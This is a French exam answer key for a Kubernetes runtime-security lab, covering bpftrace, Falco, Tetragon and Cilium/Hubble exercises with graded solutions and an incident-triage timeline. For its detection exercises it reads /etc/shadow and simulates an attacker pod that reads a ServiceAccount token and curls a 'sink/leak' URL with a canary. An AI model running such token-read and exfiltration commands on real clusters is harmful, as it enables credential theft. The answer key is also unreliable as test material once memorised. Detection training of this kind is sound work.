- Autre limite possible : **couplage des versions**, une mise à jour d'agent ou de CRD affecte tous les tenants ; mesure : déploiement canari par nœud/cluster, versions épinglées, tests de compatibilité et rollback. Une plateforme partagée n'est pas une frontière de sécurité au niveau noyau : les tenants très sensibles doivent être isolés.

## E.9 Examen : Partie 2 : corrigés des exercices pratiques

Les cinq exercices sont indépendants mais partagent le cluster `exam`. La correction valorise les **preuves** : manifestes, commandes, sorties, tests positifs et négatifs, mesures et limites. Un exercice sans fichier `rapport.md` ou sans nettoyage perd des points même si les commandes ont fonctionné.

### E.9.1 Exercice A : eBPF et observabilité runtime (12 points)

**Attendu** : pod `lab-obs` dans `exam-obs`, filtre PID ou cgroup, comptage des `execve` et ouvertures de fichiers pendant 20 s, volume d'événements, CPU/pertes, comparaison avec une collecte plus large, preuve de portée et test négatif.

**Manifeste et préparation** :

```bash
kubectl create namespace exam-obs
kubectl -n exam-obs run lab-obs --image=debian:12-slim --restart=Never --command -- \
  sh -c 'while true; do /bin/true; cat /etc/hostname >/dev/null; sleep 0.2; done'
kubectl -n exam-obs wait --for=condition=Ready pod/lab-obs --timeout=120s
kubectl -n exam-obs get pod lab-obs -o jsonpath='{.metadata.uid}{"\n"}'
kubectl -n exam-obs get pod lab-obs -o jsonpath='{.status.containerStatuses[0].containerID}{"\n"}'
```

**Identité et filtre cgroup** : récupérez l'ID de conteneur et le PID hôte du processus principal à partir de l'inspection CRI, puis le chemin cgroup v2 :

```bash
CID=$(kubectl -n exam-obs get pod lab-obs \
  -o jsonpath='{.status.containerStatuses[0].containerID}' | sed 's#.*://##')
# Sur le nœud qui héberge le pod :
HOST_PID=$(sudo crictl inspect "$CID" | jq -r '.info.pid')
cat /proc/"$HOST_PID"/cgroup
stat -fc %T /sys/fs/cgroup
```

La ligne cgroup v2 ressemble à `0::/kubepods/...` (cgroupfs) ou à un chemin `kubepods.slice/...` (driver systemd). Le chemin monté sur le nœud est en général `/sys/fs/cgroup` suivi du chemin relatif, mais le montage et le namespace cgroup varient avec kind et le runtime : vérifiez que le répertoire existe et notez le chemin exact. Sur ce TP, le filtre **cgroup** est le bon choix, car la boucle lance des processus enfants (`/bin/true`, `cat`, `sleep`) qui ont chacun leur PID. Un filtre `pid == <PID_HOTE>` sur le seul PID du shell ne verrait ni leurs `execve` ni leurs `openat` ; il ne serait acceptable que pour une charge mono-processus. Le filtre cgroup couvre tous les descendants du conteneur.

`bpftrace` expose le builtin `cgroup` (ID du cgroup courant, via `bpf_get_current_cgroup_id`, cgroup v2) et la fonction `cgroupid()` qui résout un chemin en ID. Exemple avec `<CHEMIN_CGROUP>` à remplacer par le chemin monté (par exemple `/sys/fs/cgroup/kubepods/...`) :

```bash
sudo timeout -s INT 20 bpftrace -e '
tracepoint:syscalls:sys_enter_execve /cgroup == cgroupid("<CHEMIN_CGROUP>")/
{
  @exec[comm] = count();
}
tracepoint:syscalls:sys_enter_openat /cgroup == cgroupid("<CHEMIN_CGROUP>")/
{
  @open[comm, str(args->filename)] = count();
}'
```

Le `timeout -s INT` envoie SIGINT pour que `bpftrace` imprime ses maps. Selon la version, vérifiez que les maps sont bien affichées ; sinon, terminez avec `Ctrl-C` ou intégrez `interval:s:20 { exit(); }` et vérifiez le comportement. Si `cgroup`/`cgroupid()` n'est pas disponible dans votre version ou si le chemin cgroup n'est pas résolu depuis le namespace du nœud, utilisez une méthode équivalente (politique Tetragon namespacée, outil cgroup-aware) ou filtrez l'ensemble des PID descendants en documentant la méthode ; ne vous contentez pas d'un PID unique pour une charge qui fork.

**Ordres de grandeur** : la boucle dort 0,2 s et exécute `/bin/true`, `cat` et `sleep`, soit trois `execve` par itération (plus l'exécution initiale du shell). Sur 20 s, on attend de l'ordre de **80 à 100 itérations**, donc environ **240 à 300 `execve`**. Chaque `cat` ouvre `/etc/hostname` (environ 80 à 100 fois), mais le comptage de tous les `openat` du cgroup inclut aussi les ouvertures du chargeur dynamique et des bibliothèques à chaque exécution : le volume total peut donc être supérieur à 100. Le rapport doit distinguer le total des ouvertures et le compteur spécifique `str(args->filename) == "/etc/hostname"`. Les valeurs exactes varient avec le temps de démarrage, la charge et la période réelle ; ne présentez pas un chiffre comme une constante.

**Volume, CPU et pertes** :

- Relevez le nombre d'événements remontés et, si possible, le CPU du processus `bpftrace` ou du collecteur (`pidstat`, `/usr/bin/time -v`, métriques de l'agent). Séparez le coût du hook (toujours présent pour chaque événement système) du coût de transport (événements non filtrés).
- Refaites la même collecte pendant 20 s **sans filtre cgroup**, ou avec un filtre plus large, et comparez : le compteur global doit être supérieur ou égal, souvent très supérieur sur un hôte actif. Le filtre noyau ne supprime pas l'exécution du programme sur chaque tracepoint, mais il évite la copie vers le ring buffer des événements non retenus.
- Cherchez les pertes/erreurs : messages `lost` de `bpftrace`, compteurs de drops de l'outil ou de l'agent, saturation CPU. Un compteur agrégé réduit fortement les pertes par rapport à un `printf` par occurrence ; il ne les rend pas impossibles.
- Test comparatif utile : remplacez `@exec = count()` par `printf(...)` sur une courte durée et montrez l'augmentation du volume et du CPU. Vous n'avez pas besoin de le laisser 20 s si le volume est élevé.

**Portée et test négatif** :

1. Exécutez le même type de collecte sans filtre pendant quelques secondes et montrez des événements d'un autre processus/conteneur du nœud : le hook est global, le filtre est ce qui limite la portée.
2. Pendant la collecte filtrée, lancez une commande dans un autre pod ou un autre processus : elle ne doit pas apparaître dans les maps filtrées.
3. Vérifiez qu'aucun `bpftrace` ne reste (`pgrep -a bpftrace`) et supprimez le pod/namespace à la fin.

**Analyse des limites attendue** : charge synthétique et périodique, machine partagée, fréquence CPU et cache, surcoût de `bpftrace`, échantillonnage ou agrégation, réutilisation de PID, résolution du chemin cgroup et namespace, attachement tardif, pertes éventuelles, et fait que le comptage des appels ne mesure pas la latence applicative. Un bon rapport compare plusieurs exécutions et ne conclut pas d'un seul chiffre.

**Barème** : filtrage et portée maîtrisés (4), comptage et preuve du volume (3), mesure/estimation du coût et des pertes (3), analyse des limites et test négatif/comparatif (2).

### E.9.2 Exercice B : Falco : règle, exception et non-blocage (12 points)

**Attendu** : driver et déploiement vérifiés, règle de lecture de `/etc/shadow`, exception étroite pour une commande légitime, preuve que l'action n'est pas bloquée, test négatif et vérification des drops/erreurs.

**Déploiement** : installez Falco dans le cluster d'examen avec `driver.kind: modern_ebpf` (ou `auto` documenté) et une règle custom. Exemple de valeurs :

```yaml
driver:
  kind: modern_ebpf
falco:
  json_output: true
customRules:
  exam-rules.yaml: |-
    - rule: Exam Read Shadow in Container
      desc: Lecture de /etc/shadow dans un conteneur
      condition: >
        evt.type in (open, openat, openat2)
        and evt.is_open_read=true
        and fd.name=/etc/shadow
        and container
      output: >
        Exam shadow read (pod=%k8s.pod.name proc=%proc.name
        file=%fd.name container=%container.name ns=%k8s.ns.name)
      priority: WARNING
      tags: [filesystem, mitre_credential_access]
      exceptions:
        - name: authorized-reader
          fields: [proc.name, k8s.ns.name, container.name]
          comps: [=, =, =]
          values:
            - [legit-reader, exam-falco, lab-falco]
```

Vérifiez le driver dans les logs, l'état du DaemonSet et le chargement de la règle :

```bash
kubectl -n falco rollout status ds/falco --timeout=180s
kubectl -n falco logs ds/falco -c falco --tail=150 \
  | grep -iE 'driver|modern|loading rules|exam-rules|error|drop' || true
```

**Pod de test et cas positif** :

```bash
kubectl create namespace exam-falco
kubectl -n exam-falco run lab-falco --image=debian:12-slim --restart=Never --command -- sleep 3600
kubectl -n exam-falco wait --for=condition=Ready pod/lab-falco --timeout=120s
# Dans un terminal : suivez les logs Falco
kubectl -n falco logs -f -l app.kubernetes.io/name=falco -c falco
# Dans un autre terminal :
kubectl -n exam-falco exec lab-falco -- sh -c 'cat /etc/shadow >/dev/null; echo shadow_exit=$?'
```

Attendu : alerte `Exam Read Shadow in Container` avec le bon pod, `process=cat`, `file=/etc/shadow`, priorité WARNING. Le code de sortie est 0 si le processus est root dans le conteneur ; s'il n'est pas root, l'ouverture peut échouer avec un code non nul, mais la tentative d'ouverture doit rester visible si la règle cible l'ouverture. **Ne mettez pas `evt.arg.res=0`** dans la condition de détection : vous rateriez les tentatives refusées par les permissions.

**Exception étroite et test voisin** :

```bash
kubectl -n exam-falco exec lab-falco -- cp /bin/cat /tmp/legit-reader
kubectl -n exam-falco exec lab-falco -- sh -c \
  '/tmp/legit-reader /etc/shadow >/dev/null; echo legit_exit=$?'
kubectl -n exam-falco exec lab-falco -- sh -c 'cat /etc/shadow >/dev/null; echo cat_exit=$?'
```

Attendu : aucune alerte `Exam Read Shadow in Container` pour `legit-reader` ; l'alerte reste présente pour `cat`. Si l'exception utilise `proc.name=legit-reader` mais que le binaire est appelé par un shell, vérifiez le nom effectif dans l'alerte : `proc.name` est le nom du binaire exécuté, pas le shell père. Si l'exception utilisait le chemin du pod ou le nom de pod, elle serait trop fragile ou trop large. Une exception ne doit jamais utiliser un wildcard sur tous les processus ou tout le namespace.

**Preuve de non-blocage et pertes** :

- `cat /etc/shadow` s'exécute et le code de sortie est celui de la commande ; Falco n'a pas bloqué l'ouverture. Comparez éventuellement le hash du contenu ou sa taille avant/après pour montrer que l'action a bien eu lieu.
- Vérifiez les erreurs de chargement et les pertes dans les logs et, si le webserver de métriques est activé, dans `/metrics` via un port-forward vers un pod Falco. Les noms de métriques dépendent de la version ; cherchez les compteurs de drops, d'événements et d'erreurs de chargement. Un `drops=0` local ne couvre pas les pertes du collecteur/SIEM.

**Test négatif** : `cat /etc/hostname` ne doit pas déclencher la règle custom. Testez aussi sans TTY, si vous avez une règle de shell interactif, pour distinguer les règles.

**Barème** : driver et déploiement vérifiés (3), règle positive fonctionnelle (3), exception étroite et test négatif (3), preuve de non-blocage et vérification des pertes/erreurs (3). Points perdus si l'exception est trop large, si aucune preuve de code de sortie n'est fournie ou si les drops ne sont pas vérifiés.

### E.9.3 Exercice C : Tetragon : observation puis enforcement ciblé (12 points)

**Attendu** : namespace `exam-tetragon`, politique namespacée ou sélecteur étroit qui observe `/tmp/exam-deny` avec `Post`, test positif et négatif, politique `Sigkill` ciblée avec preuve de non-impact, rollback et analyse de risque.

**Pod et observation** :

```bash
kubectl create namespace exam-tetragon
kubectl -n exam-tetragon run lab-tetragon --image=debian:12-slim --restart=Never \
  --command -- sleep 3600
kubectl -n exam-tetragon wait --for=condition=Ready pod/lab-tetragon --timeout=120s
kubectl -n exam-tetragon exec lab-tetragon -- sh -c \
  'printf "#!/bin/sh\necho should-not-run\n" > /tmp/exam-deny; chmod +x /tmp/exam-deny'
kubectl -n exam-tetragon exec lab-tetragon -- sh -c \
  'printf "#!/bin/sh\necho ok\n" > /tmp/exam-ok; chmod +x /tmp/exam-ok'
```

Politique d'observation :

```yaml
apiVersion: cilium.io/v1alpha1
kind: TracingPolicyNamespaced
metadata:
  name: exam-exec-observe
  namespace: exam-tetragon
spec:
  kprobes:
    - call: "sys_execve"
      syscall: true
      args:
        - index: 0
          type: "string"
      selectors:
        - matchArgs:
            - index: 0
              operator: "Equal"
              values: ["/tmp/exam-deny"]
          matchActions:
            - action: Post
```

```bash
# Enregistrez la politique exam-exec-observe ci-dessus dans /tmp/exam-exec-observe.yaml
kubectl apply -f /tmp/exam-exec-observe.yaml
# Flux d'événements :
kubectl exec -n kube-system ds/tetragon -c tetragon -- \
  tetra getevents -o compact --pods lab-tetragon
# Dans un autre terminal :
kubectl -n exam-tetragon exec lab-tetragon -- /tmp/exam-deny
kubectl -n exam-tetragon exec lab-tetragon -- /tmp/exam-ok
```

Attendu : événement `process_kprobe` pour `sys_execve` avec `/tmp/exam-deny`, le pod et le parent ; `should-not-run` s'affiche car `Post` n'empêche rien ; aucun événement pour `/tmp/exam-ok`. Le test positif doit être visible dans le flux ou dans `export-stdout` ; conservez un extrait JSON. Si l'événement n'apparaît pas, vérifiez le namespace de la politique, le sélecteur, le chemin et l'architecture (`__x64_sys_execve`/`__arm64_sys_execve` si le symbole `sys_execve` n'est pas disponible).

**Enforcement ciblé et non-impact** :

```yaml
apiVersion: cilium.io/v1alpha1
kind: TracingPolicyNamespaced
metadata:
  name: exam-exec-enforce
  namespace: exam-tetragon
spec:
  kprobes:
    - call: "sys_execve"
      syscall: true
      args:
        - index: 0
          type: "string"
      selectors:
        - matchArgs:
            - index: 0
              operator: "Equal"
              values: ["/tmp/exam-deny"]
          matchActions:
            - action: Sigkill
```

```bash
# Enregistrez la politique exam-exec-enforce ci-dessus dans /tmp/exam-exec-enforce.yaml
kubectl apply -f /tmp/exam-exec-enforce.yaml
kubectl -n exam-tetragon exec lab-tetragon -- /tmp/exam-deny; echo "deny_exit=$?"
kubectl -n exam-tetragon exec lab-tetragon -- /tmp/exam-ok; echo "ok_exit=$?"
kubectl -n exam-tetragon exec lab-tetragon -- true; echo "alive_exit=$?"
kubectl -n exam-tetragon get pod lab-tetragon
```

Attendu : `deny_exit=137` (ou message de terminaison par SIGKILL), `should-not-run` absent ; `ok_exit=0` et `alive_exit=0` ; le pod reste `Running`. Le kill ne vise que le processus qui exécute `/tmp/exam-deny` ; il tue généralement le shell appelant ou le processus d'exécution, pas le pod entier. Vérifiez que le pod n'a pas redémarré (`RESTARTS=0`).

**Rollback et risque** :

```bash
kubectl delete tracingpolicynamespaced exam-exec-enforce -n exam-tetragon
# ou, selon la version/le scope :
kubectl delete tracingpolicy exam-exec-enforce --ignore-not-found
kubectl -n exam-tetragon exec lab-tetragon -- /tmp/exam-deny; echo "after_rollback=$?"
# Après avoir archivé les preuves :
kubectl delete namespace exam-tetragon --ignore-not-found
rm -f /tmp/exam-exec-observe.yaml /tmp/exam-exec-enforce.yaml
```

Attendu : `after_rollback=0` et le script s'exécute de nouveau ; conservez la preuve. Risques : une politique d'enforcement peut bloquer un chemin légitime si le sélecteur est trop large ; `Sigkill` n'annule pas les effets déjà produits ; une suppression de politique peut être asynchrone (attendez la disparition et testez) ; en production, le rollback doit être autorisé, journalisé et suivi d'une remédiation. Testez le voisin dans le même namespace et, si possible, dans un autre namespace, pour montrer le cloisonnement.

**Barème** : politique d'observation ciblée (3), test positif/négatif (3), enforcement ciblé prouvé et non destructif pour le reste du namespace (3), rollback et analyse de risque (3).

### E.9.4 Exercice D : Cilium et Hubble : isolement et preuve réseau (12 points)

**Attendu** : namespace `exam-net`, deux applications HTTP et Services, connectivité initiale prouvée, politique allow-list, refus prouvé par Hubble, test négatif, option L7/DNS, retrait de la politique et rollback vérifié, analyse des risques.

**Déploiement** :

```bash
kubectl create namespace exam-net
kubectl -n exam-net create deployment app-a --image=nginx:alpine
kubectl -n exam-net create deployment app-b --image=nginx:alpine
kubectl -n exam-net expose deployment app-a --name=app-a --port=80 --target-port=80
kubectl -n exam-net expose deployment app-b --name=app-b --port=80 --target-port=80
kubectl -n exam-net rollout status deployment/app-a --timeout=120s
kubectl -n exam-net rollout status deployment/app-b --timeout=120s
# Vérifiez les labels générés (app=app-a/app-b selon la version de kubectl) et adaptez les sélecteurs :
kubectl -n exam-net get pods --show-labels
```

Si `kubectl create deployment` ne pose pas les labels `app=app-a`/`app=app-b`, ajoutez-les dans un manifeste ou utilisez les labels réellement présents. L'image `nginx:alpine` ne contient pas `curl` ; utilisez BusyBox `wget` pour les tests depuis les pods, ou un pod client séparé avec `curl`. Test initial :

```bash
kubectl -n exam-net exec deploy/app-a -- wget -q -O /dev/null -T 5 http://app-b/; echo "a_vers_b_initial=$?"
kubectl -n exam-net exec deploy/app-b -- wget -q -O /dev/null -T 5 http://app-a/; echo "b_vers_a_initial=$?"
cilium status --wait
hubble status
```

Attendu : les deux tests initiaux réussissent (code de sortie 0 ; avec `wget -S`, en-tête HTTP 200) ; Cilium et Hubble sont opérationnels. Sans Hubble relay joignable, lancez `cilium hubble port-forward` et vérifiez que la CLI pointe vers le bon port.

**Politique allow-list** : la politique ci-dessous cible `app-b` et n'autorise en entrée que `app-a` sur TCP/80, avec un egress vide pour empêcher `app-b` d'initier des flux. Pour rendre l'allow-list stricte dans les deux sens, ajoutez une seconde politique pour `app-a` qui n'autorise en sortie que `app-b` et le DNS. Adaptez les labels si votre déploiement en génère d'autres.

```yaml
apiVersion: cilium.io/v1alpha2
kind: CiliumNetworkPolicy
metadata:
  name: app-b-allow-a
spec:
  endpointSelector:
    matchLabels:
      app: app-b
  ingress:
    - fromEndpoints:
        - matchLabels:
            app: app-a
      toPorts:
        - ports:
            - port: "80"
              protocol: TCP
  egress: []
---
apiVersion: cilium.io/v1alpha2
kind: CiliumNetworkPolicy
metadata:
  name: app-a-egress
spec:
  endpointSelector:
    matchLabels:
      app: app-a
  ingress: []
  egress:
    - toEndpoints:
        - matchLabels:
            app: app-b
      toPorts:
        - ports:
            - port: "80"
              protocol: TCP
    - toEndpoints:
        - matchLabels:
            "k8s:io.kubernetes.pod.namespace": kube-system
            "k8s-app": kube-dns
      toPorts:
        - ports:
            - port: "53"
              protocol: UDP
          rules:
            dns:
              - matchPattern: "*.exam-net.svc.cluster.local."
```

```bash
# Enregistrez les politiques app-b-allow-a et app-a-egress ci-dessus dans /tmp/exam-net-policies.yaml
kubectl -n exam-net apply -f /tmp/exam-net-policies.yaml
kubectl -n exam-net exec deploy/app-a -- wget -q -O /dev/null -T 5 http://app-b/; echo "a_vers_b=$?"
kubectl -n exam-net exec deploy/app-b -- wget -q -O /dev/null -T 5 http://app-a/ \
  || echo "b_vers_a_refuse (code=$?)"
kubectl -n exam-net exec deploy/app-b -- wget -q -O /dev/null -T 5 http://example.com/ \
  || echo "b_vers_externe_refuse (code=$?)"
hubble observe --namespace exam-net --verdict DROPPED --last 30
```

Attendu : `a_vers_b=0` (en-tête HTTP 200 avec `wget -S`) ; `b_vers_a` et la sortie externe échouent (timeout ou refus, code non nul) ; Hubble montre des flux `DROPPED` avec les identités/bons labels et une raison de type `POLICY_DENIED`. Le `egress: []` de `app-b` bloque ses initiations ; les réponses à une connexion entrante autorisée sont normalement suivies par conntrack, mais vérifiez-le sur votre version. Si le DNS est nécessaire à `app-b` pour d'autres usages, n'ajoutez que la règle minimale requise, jamais tout le namespace. `wget` vers `example.com` peut aussi échouer pour des raisons de DNS ou de réseau hors politique : vérifiez dans Hubble la raison du `DROPPED` et testez une destination joignable avant la politique pour distinguer les causes.

**Option L7 et DNS ciblé** : ajoutez à la politique d'ingress de `app-b` une règle HTTP autorisant uniquement `GET /` depuis `app-a`. Si vous disposez de `curl` dans un client de test, testez `GET /`, `GET /admin` et `POST /` ; sinon, avec BusyBox `wget`, inspectez les en-têtes (`wget -S`) pour GET et utilisez `wget --post-data=''` pour le POST. Attendu : 200, 403, 403 ; un 404 signifie que la requête a atteint nginx et que la règle L7 n'est pas active. Pour le DNS, testez un nom autorisé et un nom jamais résolu auparavant (pour éviter le cache) ; Hubble doit montrer la requête DNS autorisée et le refus. Si `app-a` n'a pas besoin de DNS pour joindre `app-b` par IP, retirez la règle DNS et documentez pourquoi.

**Retrait/rollback et analyse de risque** :

```bash
kubectl -n exam-net delete cnp app-b-allow-a app-a-egress
# Recréez une connexion (les connexions existantes peuvent rester en conntrack) :
kubectl -n exam-net exec deploy/app-b -- wget -q -O /dev/null -T 5 http://app-a/; echo "b_vers_a_apres=$?"
```

Attendu : après suppression, une nouvelle connexion redevient possible (`b_vers_a_apres=0`, si aucune autre politique ne s'applique). Documentez ce que vous auriez dû vérifier avant la production : inventaire des flux Hubble, dépendances DNS, sondes de santé et accès API, métriques, ingress/egress, `hostNetwork`, politiques Kubernetes coexistantes et politiques Cilium cumulées, `cilium policy get`, canari, test de non-régression et plan de retour arrière. Risques : refus de flux légitimes, blocage du DNS ou des sondes, politique trop large, oubli des flux de réponse/conntrack, et faux sentiment de sécurité si l'attaquant passe par un chemin non couvert (hôte, `hostNetwork`, autre CNI).

**Barème** : connectivité initiale prouvée (2), politique allow-list fonctionnelle (4), refus prouvé et test négatif (3), retrait/rollback et analyse de risque (3).

### E.9.5 Exercice E : Détection, corrélation, confinement et preuves (12 points)

**Attendu** : scénario reproductible avec victim/attacker, au moins deux sources, tableau de corrélation UTC sans double comptage, alerte enrichie et dédupliquée, quarantaine sans destruction, preuves hashées et journal de décision.

**Scénario reproductible** :

```bash
kubectl create namespace exam-net
kubectl -n exam-net create sa victim-sa
kubectl -n exam-net run victim --image=nginx:alpine --labels app=victim \
  --overrides='{"spec":{"serviceAccountName":"victim-sa"}}' --port=80
kubectl -n exam-net expose pod victim --name=victim --port=80 --target-port=80
kubectl -n exam-net run sink --image=nginx:alpine --labels app=sink --port=80
kubectl -n exam-net expose pod sink --name=sink --port=80 --target-port=80
kubectl -n exam-net run attacker --image=nicolaka/netshoot --labels app=attacker \
  --overrides='{"spec":{"serviceAccountName":"victim-sa"}}' --command -- sleep 3600
kubectl -n exam-net wait --for=condition=Ready pod/victim pod/sink pod/attacker --timeout=120s
```

**Point de modélisation** : un pod `attacker` ne peut pas lire le système de fichiers d'un autre pod `victim` sans accès à l'hôte ou volume partagé. Pour un scénario reproductible, le pod `attacker` porte le **même ServiceAccount** `victim-sa` et lit le jeton projeté dans son propre conteneur : il démontre la compromission d'un pod qui utilise l'identité de la victime. Une lecture inter-pods réelle nécessiterait une hypothèse d'accès supplémentaire (nœud compromis, volume partagé, exécution dans le pod) qu'il faut expliciter ; ne la présentez pas comme un comportement Kubernetes normal.

**Séquence contrôlée et sources** :

```bash
kubectl -n exam-net exec attacker -- sh -c '
  T=$(head -c 16 /var/run/secrets/kubernetes.io/serviceaccount/token)
  printf "token_prefix_sha256="; printf "%s" "$T" | sha256sum
  curl -s -m 3 -o /dev/null "http://sink/leak?d=CANARI"
  rc=$?
  echo exfil_attempt=$rc
  exit 0'
kubectl -n exam-net logs sink --tail=10
```

Remplacez `CANARI` par une chaîne non secrète et datée ; ne transmettez jamais le jeton complet. Si l'objectif pédagogique exige un envoi de jeton, utilisez une portion tronquée et rédigez-la dans le rapport. Le test prouve la lecture du jeton, l'exécution d'un outil réseau et une tentative de flux vers le service local ; la réception par `sink` est une confirmation applicative distincte.

Sources attendues (au moins deux, idéalement trois) :

| Source | Événement attendu | Portée exacte |
|---|---|---|
| Falco | Règle de lecture du jeton, priorité CRITICAL, pod `attacker` | Ouverture en lecture du chemin ; ne prouve pas l'exfiltration |
| Tetragon | `execve` de `curl` ou `tcp_connect` vers `sink`, pod `attacker`, `exec_id` | Exécution ou tentative de connexion ; ne prouve pas le succès HTTP |
| Hubble | Flux `attacker -> sink:80` `ALLOWED` | Décision du datapath Cilium ; ne prouve pas le contenu |
| Logs `sink` | `GET /leak?d=CANARI` | Confirmation applicative de réception ; à rédiger si canari |
| Audit K8s | Événements API éventuels du SA | À n'utiliser que s'il est réellement activé et collecté ; ne pas inventer une source absente |

Collectez les événements avec horodatage UTC. Pour Falco/Tetragon, privilégiez la sortie JSON ou les champs structurés ; pour Hubble, `-o json`. Normalisez les heures : les timestamps des logs peuvent être locaux ou UTC selon l'agent ; notez le fuseau et la dérive.

**Tableau de corrélation** : exemple de format (les heures sont illustratives, remplacez-les par vos valeurs réelles) :

| UTC | Source | Pod UID / pod | Conteneur / processus | Fait et clé de jointure | Confirmé / distinct ? |
|---|---|---|---|---|---|
| `2026-06-15T09:40:01.120Z` | Falco | UID `...` / `attacker` | `...` / `cat` ou `sh` | Ouverture de `.../token`, clé `pod_uid + fd.name + heure` | Oui ; fait distinct |
| `2026-06-15T09:40:01.350Z` | Tetragon | même UID / `attacker` | `exec_id=...`, `curl` | `execve(curl)`, clé `pod_uid + exec_id` | Oui ; fait distinct |
| `2026-06-15T09:40:01.600Z` | Hubble | labels `app=attacker` / IP | identité réseau | `ALLOWED attacker -> sink:80`, clé `pod_uid/IP + destination + heure` | Oui ; décision réseau |
| `2026-06-15T09:40:01.700Z` | nginx `sink` | service `sink` | requête HTTP | `GET /leak?d=CANARI` | Oui ; confirmation applicative |
| `2026-06-15T09:40:02Z` | SIEM | cas | alertes Falco/Tetragon | deux alertes rattachées au même `correlation_id` | Agrégat ; ne pas compter deux fois le même événement source |

Le tableau doit préciser ce qui est **le même fait** (doublon d'une même source ou même événement normalisé) et ce qui est **un fait distinct** (lecture, exécution, connexion, requête HTTP). Falco et Tetragon ne décrivent pas la même action : la lecture du jeton et l'exécution de `curl` sont deux étapes causales distinctes. En revanche, deux alertes SIEM issues de la même alerte Falco sont un doublon. Utilisez `pod UID` (pas seulement le nom), `container ID`, `exec_id`, l'IP au moment du flux et une fenêtre courte ; ne joignez pas seulement sur « même pod, même minute ».

**Alerte enrichie et déduplication** :

```yaml
title: "Lecture de jeton ServiceAccount suivie d'une exécution réseau et d'un flux sortant"
severity: high
tenant: exam
asset: "pod/attacker (ns exam-net)"
service_account: "exam-net/victim-sa"
summary: "Lecture du jeton, exécution de curl et flux vers sink:80 dans une fenêtre de quelques secondes"
correlation_id: "exam-net:attacker:<pod_uid>:<fenetre>"
events: [falco_id, tetragon_exec_id, hubble_flow_id, sink_log_ref]
owner: "SOC/IR"
actions: ["vérifier confinement", "préserver preuves", "révoquer identité"]
```

Déduplication proposée : empreinte `(source, source_event_id)` ou `(source, pod_uid, container_id, exec_id, action, cible, timestamp_arrondi)` pour les doublons stricts ; agréger les faits distincts sous un même `correlation_id` sans les fusionner en un seul compteur. Conservez les événements bruts, les identifiants de source et un compteur de faits uniques ; marquez la confiance.

**Confinement sans destruction** :

```yaml
apiVersion: cilium.io/v1alpha2
kind: CiliumNetworkPolicy
metadata:
  name: quarantine-attacker
spec:
  endpointSelector:
    matchLabels:
      app: attacker
  ingress: []
  egress: []
```

```bash
# Enregistrez la politique quarantine-attacker ci-dessus dans /tmp/exam-quarantine-attacker.yaml
kubectl -n exam-net apply -f /tmp/exam-quarantine-attacker.yaml
kubectl -n exam-net exec attacker -- curl -s -m 3 -o /dev/null http://sink/ \
  || echo "egress_bloque=$?"
kubectl -n exam-net get pod attacker -o wide
hubble observe --namespace exam-net --verdict DROPPED --last 30
```

Attendu : le `curl` échoue, Hubble montre `DROPPED` `attacker -> sink`, et le pod reste `Running`. Vérifiez que le sélecteur `app=attacker` ne touche ni `victim` ni `sink` ; testez une **nouvelle** connexion, car conntrack peut maintenir une connexion existante. Ne supprimez pas le pod pour confiner : la quarantaine réseau préserve la mémoire, les fichiers et l'état du conteneur. Après capture des preuves, révoquez l'identité (RBAC, SA/jetons) et vérifiez l'effet avec l'audit ; une révocation ne rend pas inoffensive une copie déjà exfiltrée.

**Preuves, hashes et journal** :

```bash
mkdir -p /exam/rendu/exE/evidence
date -u +%Y-%m-%dT%H:%M:%SZ > /exam/rendu/exE/evidence/collecte_utc.txt
kubectl -n exam-net get pod attacker -o yaml > /exam/rendu/exE/evidence/attacker-pod.yaml
kubectl -n exam-net get sa victim-sa -o yaml > /exam/rendu/exE/evidence/sa-victim.yaml
kubectl -n exam-net logs sink > /exam/rendu/exE/evidence/sink.log
# Ajoutez les sorties Falco, Tetragon et Hubble collectées avant/pendant l'action.
sha256sum /exam/rendu/exE/evidence/* > /exam/rendu/exE/evidence/SHA256SUMS
sha256sum -c /exam/rendu/exE/evidence/SHA256SUMS
```

Le journal de décision doit contenir au minimum : heure UTC, acteur, décision, justification, commande ou manifeste, résultat, hash de la preuve, approbateur. Ajoutez la chronologie et la décision de confinement, puis nettoyez après archivage :

```bash
kubectl -n exam-net delete cnp quarantine-attacker
kubectl delete namespace exam-net --ignore-not-found
rm -f /tmp/exam-net-policies.yaml /tmp/exam-quarantine-attacker.yaml
```

**Barème** : scénario reproductible (2), corrélation UTC sans double comptage (3), alerte priorisée et dédupliquée (2), confinement sans destruction et preuve réseau (3), collecte hashée et chronologie (2). Ne perdez pas de points pour un canari non secret ; perdez-en si un jeton réel apparaît dans le rapport, si le pod est supprimé avant collecte ou si le tableau ne distingue pas les faits.

## E.10 Examen : Partie 3 : corrigé du cas d'incident (20 points)

Le cas Meridian Quant est un exercice de **triage sous incertitude**. Le corrigé ne consiste pas à inventer une histoire complète : il faut distinguer ce qui est observé, ce qui est probable, ce qui est distinct, ce qui manque et ce que l'on ne peut pas conclure. Les réponses doivent être priorisées, horodatées en UTC et accompagnées de preuves.

### E.10.1 Question 1 : Triage et chronologie (6 points)

#### A. Conversion horaire et incertitudes

Le nœud `prod-node-2` présente deux anomalies :

1. un écart de **+3 secondes** : son horloge avance de 3 s, donc pour obtenir l'heure vraie il faut **retrancher 3 s** aux événements de ce nœud ;
2. des événements horodatés localement en **UTC+02** dans une partie des exports, alors que le suffixe affiché est `Z`.

La lecture de référence de l'énoncé (convertir le local +02, puis corriger l'avance de 3 s) donne :

| Événement brut | Lecture de référence : local +02 puis -3 s | Lecture alternative : champ déjà UTC puis -3 s | Incertitude |
|---|---|---|---|
| Falco `09:31:02Z`, `clock=node-local+02` | `07:30:59Z` | `09:30:59Z` | ±1 s ; le suffixe `Z` contredit l'annotation locale |
| Tetragon `09:31:03Z`, `clock=node-local+02` | `07:31:00Z` | `09:31:00Z` | ±1 s ; même contradiction |
| Hubble `09:31:05Z`, nœud `prod-node-2`, pas de champ `clock` | `07:31:02Z` si l'anomalie +02 s'applique aussi | `09:31:02Z` si le champ est déjà UTC | La plus grande incertitude : anomalie « dans une partie des exports » seulement |
| Audit K8s `09:32:10Z` | `09:32:10Z` (supposé UTC, API server) | `09:32:10Z` | Ne pas appliquer la dérive du nœud sans preuve ; sourceIP à mapper |
| SIEM `09:33:00Z` | `09:33:00Z` (heure d'ingestion/alerte) | `09:33:00Z` | Ce n'est pas nécessairement l'heure de l'événement |
| Rollback `09:36:00Z`, suppression `09:36:20Z`, métriques `09:37:00Z` | Heures de plateforme, supposées UTC | Idem | Vérifier l'horloge du contrôleur/collecteur |

